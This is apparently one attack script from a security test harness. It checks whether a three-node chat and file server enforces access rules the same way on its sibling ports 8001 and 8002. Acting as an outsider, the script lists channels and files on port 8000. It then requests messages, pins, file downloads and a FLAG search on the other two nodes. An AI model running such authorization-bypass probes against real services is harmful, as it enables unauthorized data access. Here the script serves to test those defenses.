#!/usr/bin/env bash
# ATTACK: repeat the core reads against the cluster's sibling nodes (ports 8001, 8002).
# RULE:   an access rule must hold on every node; all three share one SQLite DB, so the data
#         is identical and the ACL must be too.
# WHY IT MAY WORK: supervisor.py runs server.py three times (PORT 8000/8001/8002). A check added
#         or state cached on the node we usually hit can be absent on a sibling, so a read that
#         403s on 8000 may answer on 8001 or 8002 against the very same rows.
# HOW:    scout on 8000 to learn ids, then for ports 8001 and 8002 GET each channel's messages
#         and pins, each file's metadata and download, and the FLAG search.
set -uo pipefail
cd "$(dirname "$0")"; . ./_lib.sh
attack <<'PY'
from _lib import *
t, me = outsider()
scout(t)
cids, fids = channel_ids(), file_ids()
for p in (8001, 8002):
    for cid in cids:
        if not alive(): break
        get(f"/api/channels/{cid}/messages?limit=200", t, port=p)
        get(f"/api/channels/{cid}/pins?limit=200", t, port=p)
    for fid in fids:
        if not alive(): break
        if get(f"/api/files/{fid}", t, port=p).status != 404:
            get(f"/api/files/{fid}/download", t, port=p)
    get("/api/search?q=FLAG", t, port=p)
PY
